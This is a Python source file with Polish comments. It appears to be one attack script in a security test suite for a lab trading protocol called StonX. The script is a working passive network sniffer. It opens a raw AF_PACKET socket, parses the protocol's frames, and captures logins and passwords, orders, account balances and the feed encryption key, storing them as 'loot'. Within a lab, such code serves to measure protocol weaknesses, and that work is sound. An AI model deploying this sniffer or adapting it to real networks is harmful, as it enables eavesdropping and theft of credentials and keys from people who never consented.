"""S1 - pasywny podsłuch (napastnik widzi kopię ruchu z przełącznika: port mirror / przejęty switch / Wi-Fi).

Z ramek wyciąga: login i hasło (MSG_LOGIN_REQ), zlecenia (MSG_ORDER_REQ), saldo z odpowiedzi na zlecenia
i ze snapshotów (TCP oraz pierwszy chunk RUDP), klucz feedu (MSG_FEED_KEY). Rekordy TLS tylko liczy.
Działa tylko na Linuksie (AF_PACKET).

  python attacks/sniff.py --iface hA-eth0
"""
import argparse
import socket
import struct

from common import Attack, protocol, save_loot

ETH_P_ALL = 0x0003
TLS_CONTENT = {20, 21, 22, 23}
FEED_KEY_HDR = protocol.ST_HEADER.pack(protocol.MSG_FEED_KEY, 35)   # change_cipher_spec, alert, handshake, application_data


def parse_frames(payload):
    """Kolejne ramki StonX od początku segmentu (TCP_NODELAY -> wiadomość zwykle zaczyna segment)."""
    off = 0
    while len(payload) - off >= 5:
        m_type, m_len = protocol.unpack_header(payload[off:off + 5])
        if m_type == 0 or m_type > 32 or m_len > 2_000_000:
            return
        yield m_type, payload[off + 5: off + 5 + m_len], len(payload) - off - 5 >= m_len
        off += 5 + m_len


def _snapshot_balance(chunk):
    """Saldo z pierwszego chunka snapshotu RUDP albo None, gdy dane nie wyglądają na snapshot
    (szyfrogram AES-GCM). Przesunięcie 8: chunk z samym STONX_RUDP_AUTH zaczyna się od jawnego nonce."""
    import math
    for off in (0, protocol.RUDP_NONCE):
        if len(chunk) < off + 12:
            continue
        bal, n = struct.unpack_from("!dI", chunk, off)
        if math.isfinite(bal) and 0 <= bal < 1e12 and 0 < n <= 10_000_000:
            return bal
    return None


class Sniffer(Attack):
    def __init__(self):
        super().__init__("sniff")
        self.creds = set()
        self.stats.update(frames=0, tcp_segments=0, tls_records=0, plaintext_frames=0, creds_captured=0,
                          orders_captured=0, balance_leaks=0, feed_key_captured=0, rudp_chunks_seen=0, rudp_opaque_chunks=0,
                          feed_packets_seen=0)

    def on_stonx(self, m_type, body, complete, src, dst, transport):
        self.inc("plaintext_frames")
        if m_type == protocol.MSG_LOGIN_REQ and complete:
            login, password = protocol.unpack_login_req(body)
            self.inc("creds_captured")
            if (login, password) not in self.creds:
                self.creds.add((login, password))
                save_loot(creds=sorted(self.creds))
            self.event("creds", f"{src}->{dst};{login}:{password}")
        elif m_type == protocol.MSG_ORDER_REQ and complete:
            side, ticker, amount = protocol.unpack_order_req(body)
            self.inc("orders_captured")
            self.event("order", f"{src};side={side};amount={amount}")
        elif m_type == protocol.MSG_ORDER_RESP and complete:
            bal = protocol.unpack_order_resp(body)[4]
            self.inc("balance_leaks")
            self.event("balance", f"{dst};order_resp;{bal:.2f}")
        elif m_type == protocol.MSG_SNAPSHOT and len(body) >= 8:
            self.inc("balance_leaks")
            self.event("balance", f"{dst};snapshot_{transport};{struct.unpack_from('!d', body)[0]:.2f}")
        elif m_type == protocol.MSG_FEED_KEY and complete:
            mode, epoch, key = protocol.unpack_feed_key(body)
            self.inc("feed_key_captured")
            save_loot(feed_key={"mode": mode, "epoch": epoch, "key": key.hex()})
            self.event("feed_key", f"{dst};{mode};epoch={epoch}")

    def on_tcp(self, data, src, dst):
        self.inc("tcp_segments")
        if data[0] in TLS_CONTENT and data[1] == 3:   # nagłówek rekordu TLS: typ, 0x03 0x0X
            off = 0
            while len(data) - off >= 5 and data[off] in TLS_CONTENT and data[off + 1] == 3:
                self.inc("tls_records")
                off += 5 + struct.unpack_from("!H", data, off + 3)[0]
            return
        for m_type, body, complete in parse_frames(data):
            self.on_stonx(m_type, body, complete, src, dst, "tcp")
        # MSG_FEED_KEY idzie zaraz po snapshocie logowania (~200 KB), więc zwykle NIE zaczyna segmentu:
        # szukamy jego nagłówka w całym segmencie (typ 18, długość 3 + 32 B klucza)
        pos = data.find(FEED_KEY_HDR)
        if pos > 0 and len(data) >= pos + len(FEED_KEY_HDR) + 35:
            body = data[pos + 5: pos + 5 + 35]
            if body[0] in (1, 2):
                self.on_stonx(protocol.MSG_FEED_KEY, body, True, src, dst, "tcp")

    def on_udp(self, data, src, dst, dport):
        if len(data) < 5:
            return
        m_type, m_len = protocol.unpack_header(data[:5])
        if dport == 5000 and m_type in (protocol.MSG_PRICE_UPDATE, protocol.MSG_PRICE_AUTH):
            self.inc("feed_packets_seen")
        elif m_type == protocol.MSG_SNAP_DATA:
            self.inc("rudp_chunks_seen")
            tid, idx, total, chunk = protocol.unpack_snap_data(data[5:5 + m_len])
            bal = _snapshot_balance(chunk) if idx == 0 else None
            if bal is not None:                # snapshot zaczyna się od salda -> wyciek mimo TLS na TCP
                self.inc("balance_leaks")
                self.event("balance", f"{dst};snapshot_rudp;{bal:.2f}")
            elif idx == 0:
                self.inc("rudp_opaque_chunks")   # pierwszy chunk nieczytelny (STONX_RUDP_ENC)

    def run(self, iface):
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.ntohs(ETH_P_ALL))
        s.bind((iface, 0))
        s.settimeout(0.5)
        while self.running:
            try:
                frame = s.recv(65535)
            except socket.timeout:
                continue
            self.inc("frames")
            if len(frame) < 34 or frame[12:14] != b"\x08\x00":   # tylko IPv4
                continue
            ip = frame[14:]
            ihl = (ip[0] & 0x0F) * 4
            proto = ip[9]
            src, dst = socket.inet_ntoa(ip[12:16]), socket.inet_ntoa(ip[16:20])
            tot_len = struct.unpack_from("!H", ip, 2)[0]
            l4 = ip[ihl:tot_len]
            if proto == 6 and len(l4) >= 20:
                sport, dport = struct.unpack_from("!HH", l4)
                data = l4[(l4[12] >> 4) * 4:]
                if data and 5001 in (sport, dport):
                    self.on_tcp(data, f"{src}:{sport}", f"{dst}:{dport}")
            elif proto == 17 and len(l4) >= 8:
                sport, dport = struct.unpack_from("!HH", l4)
                self.on_udp(l4[8:], f"{src}:{sport}", f"{dst}:{dport}", dport)
        self.stats["unique_creds"] = [f"{u}:{p}" for u, p in sorted(self.creds)]
        self.save()


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    Sniffer().run(ap.parse_args().iface)
